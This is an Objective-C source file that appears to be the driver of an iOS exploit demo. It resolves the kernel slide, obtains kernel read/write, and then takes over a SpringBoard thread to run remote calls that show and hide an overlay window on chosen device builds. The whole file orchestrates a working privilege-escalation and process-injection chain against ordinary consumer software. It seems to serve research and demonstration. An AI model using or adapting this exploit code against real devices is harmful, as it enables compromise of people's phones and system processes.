#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"
#import <UIKit/UIKit.h>
#import <unistd.h>

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
        fsync(handle.fileDescriptor);
    } @catch (__unused NSException *exception) {
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseTakeOver); break;
        case 2: report(DemoPhaseRemoteTest); break;
        case 3: report(DemoPhaseWindow); break;
        case 4: report(DemoPhaseImage); break;
        case 5: report(DemoPhaseAnimation); break;
        case 6: report(DemoPhaseRestore); break;
        case 7: report(DemoPhaseDone); break;
        default: break;
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    CGSize screenSize = UIScreen.mainScreen.bounds.size;
    krw_duo_set_overlay_screen_size(screenSize.width, screenSize.height);
    krw_duo_remote_pet_reset();
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    __block BOOL petActive = NO;
    BOOL passed = attached && krw_duo_remote_call(^(NSInteger stage) {
        if (stage == 7) {
            petActive = YES;
            if (report) report(DemoPhaseDone);
            return;
        }
        if (!petActive) ReportRemoteCallStage(report, stage);
    }, ^(NSString *line) {
        DemoLog(line);
    }, &error);
    krw_duo_remote_pet_note_finished(passed);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunDuoStop(void (^progress)(NSInteger step))
{
    DemoLog(@"[Stop] begin");
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    DemoLog([NSString stringWithFormat:@"[Stop] connect=%d error=%@",
        connected, error.localizedDescription ?: @"none"]);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    DemoLog([NSString stringWithFormat:@"[Stop] attached=%d error=%@",
        attached, error.localizedDescription ?: @"none"]);
    BOOL passed = attached && krw_duo_remote_hide_overlay(
        ^(NSInteger stage) {
            NSInteger step = 0;
            switch (stage) {
                case 0: step = 1; break;  // find SpringBoard
                case 1: step = 2; break;  // take over SpringBoard thread
                case 2: step = 3; break;  // remote getpid check
                case 3: step = 4; break;  // hide the overlay window
                case 6: step = 5; break;  // restore state and finish
                default: break;
            }
            if (step > 0 && progress) progress(step);
        },
        ^(NSString *line) {
            DemoLog(line);
        }, &error);
    DemoLog([NSString stringWithFormat:@"[Stop] hide_overlay=%d error=%@",
        passed, error.localizedDescription ?: @"none"]);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo Hide failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

void RemoteCallStop(void (^progress)(NSInteger step), void (^done)(BOOL))
{
    void (^stepBlock)(NSInteger) = [progress copy];
    void (^report)(BOOL) = [done copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDemoTarget target = RCDemoCurrentTarget(NULL, NULL);
        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        if (!x1RemoteCall) {
            DemoLog(@"RemoteCallStop: unsupported target for overlay cleanup");
            report(NO);
            return;
        }
        BOOL finishedOK = NO;
        if (krw_duo_remote_pet_is_active()) {
            DemoLog(@"[Stop] active walking pet; requesting loop stop");
            if (stepBlock) stepBlock(1);
            if (stepBlock) stepBlock(2);
            if (stepBlock) stepBlock(3);
            krw_duo_remote_pet_request_stop();
            if (stepBlock) stepBlock(4);
            BOOL ok = NO;
            BOOL finished = krw_duo_remote_pet_wait_done(20.0, &ok);
            if (stepBlock) stepBlock(5);
            DemoLog([NSString stringWithFormat:
                @"[Stop] walking pet finished=%d ok=%d", finished, ok]);
            report(finished && ok);
            return;
        }
        if (krw_duo_remote_pet_is_finished(&finishedOK) && finishedOK) {
            DemoLog(@"[Stop] walking pet already stopped");
            if (stepBlock) {
                stepBlock(1); stepBlock(2); stepBlock(3);
                stepBlock(4); stepBlock(5);
            }
            report(YES);
            return;
        }
        DemoLog(@"[Stop] requested by app");
        if (stepBlock) stepBlock(1);
        report(RunDuoStop(stepBlock));
    });
}

void RemoteCallPetTerminateCleanup(void)
{
    if (!krw_duo_remote_pet_is_active()) return;
    DemoLog(@"[Terminate] stopping active walking pet");
    krw_duo_remote_pet_request_stop();
    BOOL ok = NO;
    BOOL finished = krw_duo_remote_pet_wait_done(3.0, &ok);
    DemoLog([NSString stringWithFormat:
        @"[Terminate] finished=%d ok=%d", finished, ok]);
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseKRW);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        report(DemoPhaseFind);
        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        if (!(x1RemoteCall && krw_duo_remote_pet_had_session())) {
            report(passed ? DemoPhaseDone : DemoPhaseFailed);
        }
    });
}
